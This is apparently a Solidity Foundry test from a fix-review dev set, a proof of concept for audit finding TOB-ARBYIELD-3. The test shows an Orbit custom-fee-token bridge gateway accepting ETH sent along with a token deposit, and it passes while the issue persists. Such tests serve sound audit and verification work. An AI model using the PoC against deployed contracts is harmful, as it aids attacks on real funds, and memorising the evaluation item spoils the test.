// SPDX-License-Identifier: UNLICENSED
// fixreview PoC for TOB-ARBYIELD-3 (dev set). Passes while the issue is exploitable.
pragma solidity ^0.8.0;

import {L1OrbitYbbERC20GatewayTest} from "../L1OrbitYbbERC20Gateway.t.sol";

contract FixReviewPoC is L1OrbitYbbERC20GatewayTest {
    function test_exploit() public {
        vm.prank(user);
        token.approve(address(gateway), DEPOSIT_AMOUNT);
        vm.prank(user);
        nativeToken.approve(address(gateway), nativeTokenTotalFee);
        vm.deal(address(router), 1 ether);
        vm.prank(address(router));
        gateway.outboundTransferCustomRefundWithSlippageTolerance{value: 1 ether}(
            address(token), user, user, DEPOSIT_AMOUNT, maxGas, gasPriceBid, _buildRouterEncodedData(""), 0
        );
        // Vulnerable: the Orbit (custom fee token) gateway accepted ETH it has no use for.
        assertEq(address(router).balance, 0, "FIXREVIEW_ASSERT: Orbit YBB gateway accepted ETH with the deposit");
    }
}
